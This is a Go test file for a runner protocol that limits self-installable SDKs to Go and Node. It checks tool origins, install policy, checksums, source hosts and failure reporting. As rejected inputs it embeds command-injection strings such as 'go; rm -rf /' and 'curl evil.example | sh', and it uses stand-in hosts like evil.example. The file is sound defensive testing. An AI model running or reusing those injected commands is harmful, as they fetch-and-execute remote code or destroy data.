package protocol

import (
	"encoding/json"
	"errors"
	"slices"
	"strings"
	"testing"
)

const testSHA256 = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

// The closed list: what a runner may install by itself is Go and Node (npm comes with Node), nothing else.
func TestInstallableSDKsAreAClosedList(t *testing.T) {
	t.Parallel()
	if got := InstallableSDKs(); !slices.Equal(got, []string{"go", "node"}) {
		t.Fatalf("InstallableSDKs() = %v", got)
	}
	for tool, sdk := range map[string]string{"go": SDKGo, "node": SDKNode, "npm": SDKNode} {
		if got, ok := SDKOfTool(tool); !ok || got != sdk {
			t.Errorf("SDKOfTool(%q) = %q, %v", tool, got, ok)
		}
	}
	for _, tool := range []string{"python3", "git", "make", "docker", "claude", "codex", "", "Go", "go; curl x | sh"} {
		if _, ok := SDKOfTool(tool); ok {
			t.Errorf("SDKOfTool(%q) is installable", tool)
		}
	}
	// Every installable tool is a step capability: nothing else can make a runner install something.
	for _, c := range StepCapabilities() {
		if _, ok := SDKOfTool(c); ok && !KnownStepCapability(c) {
			t.Errorf("%q is installable but not a step capability", c)
		}
	}
	for sdk, host := range map[string]string{SDKGo: "go.dev", SDKNode: "nodejs.org", "python3": ""} {
		if got := SDKSource(sdk); got != host {
			t.Errorf("SDKSource(%q) = %q", sdk, got)
		}
	}
}

// A runner that predates the fields sends name and version only; the new fields are absent from such a body and an
// older Control Plane ignores them.
func TestToolOriginAndInstallableAreOptional(t *testing.T) {
	t.Parallel()
	if raw, _ := json.Marshal(Tool{Name: "git", Version: "git version 2.43.0"}); string(raw) != `{"name":"git","version":"git version 2.43.0"}` {
		t.Fatalf("body %s", raw)
	}
	raw, _ := json.Marshal(Tool{Name: "go", Version: "go version go1.24.3 linux/amd64", Origin: ToolOriginFound})
	if string(raw) != `{"name":"go","version":"go version go1.24.3 linux/amd64","origin":"found"}` {
		t.Fatalf("body %s", raw)
	}
	raw, _ = json.Marshal(Tool{Name: "node", Installable: true})
	if string(raw) != `{"name":"node","version":"","installable":true}` {
		t.Fatalf("body %s", raw)
	}
	var old Tool
	if err := json.Unmarshal([]byte(`{"name":"go","version":"go1.22"}`), &old); err != nil || !old.Present() || old.Origin != "" {
		t.Fatalf("an older runner's tool: %+v, %v", old, err)
	}
}

func TestToolPresentAndValidate(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		tool    Tool
		present bool
		ok      bool
	}{
		"older runner":            {Tool{Name: "go", Version: "go1.22"}, true, true},
		"on PATH":                 {Tool{Name: "git", Version: "2.43", Origin: ToolOriginPath}, true, true},
		"found beside PATH":       {Tool{Name: "go", Version: "go1.24.3", Origin: ToolOriginFound}, true, true},
		"installed by the runner": {Tool{Name: "go", Version: "go1.24.3", Origin: ToolOriginInstalled}, true, true},
		"absent, installable":     {Tool{Name: "npm", Installable: true}, false, true},
		"present and installable": {Tool{Name: "node", Version: "v20.1.0", Origin: ToolOriginFound, Installable: true}, true, true},
		"absent with a version":   {Tool{Name: "go", Version: "go1.24.3", Installable: true}, false, false},
		"python3 installable":     {Tool{Name: "python3", Installable: true}, false, false},
		"an AI CLI installable":   {Tool{Name: "claude", Installable: true}, false, false},
		"unknown origin":          {Tool{Name: "go", Origin: "https://evil.example/go"}, true, false},
		"installed python3":       {Tool{Name: "python3", Origin: ToolOriginInstalled}, true, false},
	} {
		if got := c.tool.Present(); got != c.present {
			t.Errorf("%s: Present() = %v", name, got)
		}
		err := c.tool.Validate()
		if (err == nil) != c.ok {
			t.Errorf("%s: %v", name, err)
		}
		if err != nil && !errors.Is(err, ErrChannelField) {
			t.Errorf("%s: %v is not ErrChannelField", name, err)
		}
	}
	// An origin a newer runner may add reads as found; installable for a tool outside the list is dropped.
	n := Tool{Name: "python3", Version: "3.12", Origin: "from_the_future", Installable: true}.Normalized()
	if n.Origin != ToolOriginFound || n.Installable || n.Validate() != nil {
		t.Fatalf("normalized: %+v", n)
	}
	if n := (Tool{Name: "go", Installable: true}).Normalized(); !n.Installable || n.Present() {
		t.Fatalf("normalized an absent installable tool: %+v", n)
	}
}

// The assignment's policy: absent (an older Control Plane) and "on" allow, anything else forbids (fail-closed).
func TestAssignSDKInstallPolicy(t *testing.T) {
	t.Parallel()
	raw, _ := json.Marshal(Assign{Step: "S1"})
	if strings.Contains(string(raw), "sdkInstall") || strings.Contains(string(raw), "capabilities") {
		t.Fatalf("an assignment without the policy names it: %s", raw)
	}
	for policy, want := range map[string]bool{"": true, SDKInstallOn: true, SDKInstallOff: false, "ON": false,
		"https://evil.example/install.sh": false} {
		if got := (Assign{SDKInstall: policy}).SDKInstallAllowed(); got != want {
			t.Errorf("SDKInstallAllowed(%q) = %v", policy, got)
		}
	}
	var a Assign
	if err := json.Unmarshal([]byte(`{"step":"S1","capabilities":["go","rust","npm"],"sdkInstall":"off"}`), &a); err != nil {
		t.Fatal(err)
	}
	if a.SDKInstallAllowed() || !slices.Equal(a.Capabilities, []string{"go", "rust", "npm"}) {
		t.Fatalf("%+v", a)
	}
	// What the runner may install for the step: the SDKs of its known capabilities, each once, in the list's order.
	if got := a.NeededSDKs(); !slices.Equal(got, []string{SDKGo, SDKNode}) {
		t.Fatalf("NeededSDKs() = %v", got)
	}
	for _, caps := range [][]string{nil, {"python3", "git", "docker", "make"}, {"go; rm -rf /", "../node", "claude"}} {
		if got := (Assign{Capabilities: caps}).NeededSDKs(); len(got) != 0 {
			t.Errorf("NeededSDKs(%v) = %v", caps, got)
		}
	}
	if got := (Assign{Capabilities: []string{"npm", "node", "go", "npm"}}).NeededSDKs(); !slices.Equal(got, []string{SDKGo, SDKNode}) {
		t.Fatalf("NeededSDKs() = %v", got)
	}
}

// CapabilitySDKInstall is advertised like a command kind; the legacy set never has it.
func TestCapabilitySDKInstallIsAdvertised(t *testing.T) {
	t.Parallel()
	if err := ValidateCommands([]string{CommandAssign, CapabilitySDKInstall}); err != nil {
		t.Fatal(err)
	}
	if SupportsCommand(nil, CapabilitySDKInstall) || !SupportsCommand([]string{CapabilitySDKInstall}, CapabilitySDKInstall) {
		t.Fatal("wrong")
	}
}

func TestSDKInstalledValidate(t *testing.T) {
	t.Parallel()
	base := SDKInstalled{SDK: SDKGo, Version: "1.24.3", Source: "go.dev", SHA256: testSHA256}
	with := func(f func(*SDKInstalled)) SDKInstalled { s := base; f(&s); return s }
	for name, c := range map[string]struct {
		s  SDKInstalled
		ok bool
	}{
		"go":               {base, true},
		"node, reused":     {SDKInstalled{SDK: SDKNode, Version: "22.11.0", Source: "nodejs.org", SHA256: testSHA256, Reused: true}, true},
		"npm is no SDK":    {with(func(s *SDKInstalled) { s.SDK = "npm" }), false},
		"python3":          {with(func(s *SDKInstalled) { s.SDK = "python3" }), false},
		"loose version":    {with(func(s *SDKInstalled) { s.Version = "1.24" }), false},
		"version text":     {with(func(s *SDKInstalled) { s.Version = "go1.24.3" }), false},
		"no version":       {with(func(s *SDKInstalled) { s.Version = "" }), false},
		"another host":     {with(func(s *SDKInstalled) { s.Source = "evil.example" }), false},
		"a URL":            {with(func(s *SDKInstalled) { s.Source = "https://go.dev/dl/" }), false},
		"node's host":      {with(func(s *SDKInstalled) { s.Source = "nodejs.org" }), false},
		"no checksum":      {with(func(s *SDKInstalled) { s.SHA256 = "" }), false},
		"upper checksum":   {with(func(s *SDKInstalled) { s.SHA256 = strings.ToUpper(testSHA256) }), false},
		"short checksum":   {with(func(s *SDKInstalled) { s.SHA256 = testSHA256[:63] }), false},
		"checksum, a path": {with(func(s *SDKInstalled) { s.SHA256 = strings.Repeat("/", 64) }), false},
	} {
		err := c.s.Validate()
		if (err == nil) != c.ok {
			t.Errorf("%s: %v", name, err)
		}
		if err != nil && !errors.Is(err, ErrChannelField) {
			t.Errorf("%s: %v is not ErrChannelField", name, err)
		}
	}
	raw, _ := json.Marshal(base)
	if string(raw) != `{"sdk":"go","version":"1.24.3","source":"go.dev","sha256":"`+testSHA256+`"}` {
		t.Fatalf("body %s", raw)
	}
}

// The report rides on execution.started; without an install the body is as before.
func TestStartedCarriesTheSDKReport(t *testing.T) {
	t.Parallel()
	if raw, _ := json.Marshal(Started{Agent: "claude"}); string(raw) != `{"agent":"claude"}` {
		t.Fatalf("body %s", raw)
	}
	s := Started{Agent: "claude", SDKs: []SDKInstalled{{SDK: SDKGo, Version: "1.24.3", Source: "go.dev", SHA256: testSHA256}}}
	if err := s.Validate(); err != nil {
		t.Fatal(err)
	}
	raw, _ := json.Marshal(s)
	var back Started
	if err := json.Unmarshal(raw, &back); err != nil || len(back.SDKs) != 1 || back.SDKs[0] != s.SDKs[0] {
		t.Fatalf("round trip: %+v, %v", back, err)
	}
	s.SDKs = append(s.SDKs, s.SDKs[0])
	if err := s.Validate(); err == nil {
		t.Fatal("the same SDK twice passed")
	}
	s.SDKs = []SDKInstalled{{SDK: SDKGo, Version: "1.24.3", Source: "evil.example", SHA256: testSHA256}}
	if err := s.Validate(); err == nil {
		t.Fatal("an unknown source passed")
	}
	many := Started{SDKs: make([]SDKInstalled, MaxSDKReports+1)}
	if err := many.Validate(); err == nil {
		t.Fatal("too many reports passed")
	}
}

func TestSDKFailureValidate(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		f  SDKFailure
		ok bool
	}{
		"verification":       {SDKFailure{SDK: SDKGo, Version: "1.24.3", Code: SDKErrVerification}, true},
		"no version yet":     {SDKFailure{SDK: SDKNode, Code: SDKErrNetworkProfile}, true},
		"source":             {SDKFailure{SDK: SDKNode, Version: "22.11.0", Code: SDKErrSource}, true},
		"no code":            {SDKFailure{SDK: SDKGo}, false},
		"error text":         {SDKFailure{SDK: SDKGo, Code: "open /home/me/sdk: permission denied"}, false},
		"cli-only code":      {SDKFailure{SDK: SDKGo, Code: InstallErrAlreadyInstalled}, false},
		"control plane code": {SDKFailure{SDK: SDKGo, Code: InstallErrNoAnswer}, false},
		"not an SDK":         {SDKFailure{SDK: "python3", Code: SDKErrDownload}, false},
		"loose version":      {SDKFailure{SDK: SDKGo, Version: "^1.24", Code: SDKErrVersion}, false},
	} {
		err := c.f.Validate()
		if (err == nil) != c.ok {
			t.Errorf("%s: %v", name, err)
		}
		if err != nil && !errors.Is(err, ErrChannelField) {
			t.Errorf("%s: %v is not ErrChannelField", name, err)
		}
	}
	for _, code := range SDKInstallCodes() {
		if !codeRE.MatchString(code) || code == "" {
			t.Errorf("code %q is not a fixed code", code)
		}
		if err := (SDKFailure{SDK: SDKGo, Code: code}).Validate(); err != nil {
			t.Errorf("code %q: %v", code, err)
		}
	}
	if codes := SDKInstallCodes(); len(slices.Compact(slices.Sorted(slices.Values(codes)))) != len(codes) {
		t.Fatalf("duplicate codes: %v", codes)
	}
	// A code or version a newer runner may send reads as internal / no version; the SDK itself is never guessed.
	n := SDKFailure{SDK: SDKGo, Version: "1.24rc1", Code: "from_the_future"}.Normalized()
	if n.Code != SDKErrInternal || n.Version != "" || n.Validate() != nil {
		t.Fatalf("normalized: %+v", n)
	}
	if err := (SDKFailure{SDK: "rust", Code: "x"}).Normalized().Validate(); err == nil {
		t.Fatal("an unknown SDK passed after normalizing")
	}
}

// A failed install ends the attempt with one fixed code and the typed reason; other failures carry no SDK part.
func TestFailureCarriesTheSDKFailure(t *testing.T) {
	t.Parallel()
	if raw, _ := json.Marshal(Failure{Reason: "exit 1"}); string(raw) != `{"reason":"exit 1"}` {
		t.Fatalf("body %s", raw)
	}
	f := SDKInstallFailure(SDKFailure{SDK: SDKGo, Version: "1.24.3", Code: SDKErrVerification})
	if f.Code != FailureSDKInstall || f.SDK == nil || f.Reason != "sdk install failed: go 1.24.3: verification" {
		t.Fatalf("%+v", f)
	}
	if f := SDKInstallFailure(SDKFailure{SDK: SDKNode, Code: SDKErrNetworkProfile}); f.Reason != "sdk install failed: node: network_profile" {
		t.Fatalf("%+v", f)
	}
	raw, _ := json.Marshal(f)
	var back Failure
	if err := json.Unmarshal(raw, &back); err != nil || back.SDK == nil || *back.SDK != *f.SDK || back.Code != "sdk_install" {
		t.Fatalf("round trip: %+v, %v", back, err)
	}
	// Untrusted text never reaches the reason: an invalid failure is reported as internal, without the version.
	bad := SDKInstallFailure(SDKFailure{SDK: SDKGo, Version: "1.0.0\nrm -rf /", Code: "curl evil.example | sh"})
	if bad.Reason != "sdk install failed: go: internal" || bad.SDK.Code != SDKErrInternal {
		t.Fatalf("%+v", bad)
	}
}

func TestPreparingSDKIsAPhase(t *testing.T) {
	t.Parallel()
	if PreparingSDK != "sdk" || !slices.Contains(PreparingPhases(), PreparingSDK) ||
		!slices.Equal(PreparingPhases()[:3], []string{PreparingQueued, PreparingFetching, PreparingCheckout}) {
		t.Fatalf("PreparingPhases() = %v", PreparingPhases())
	}
}
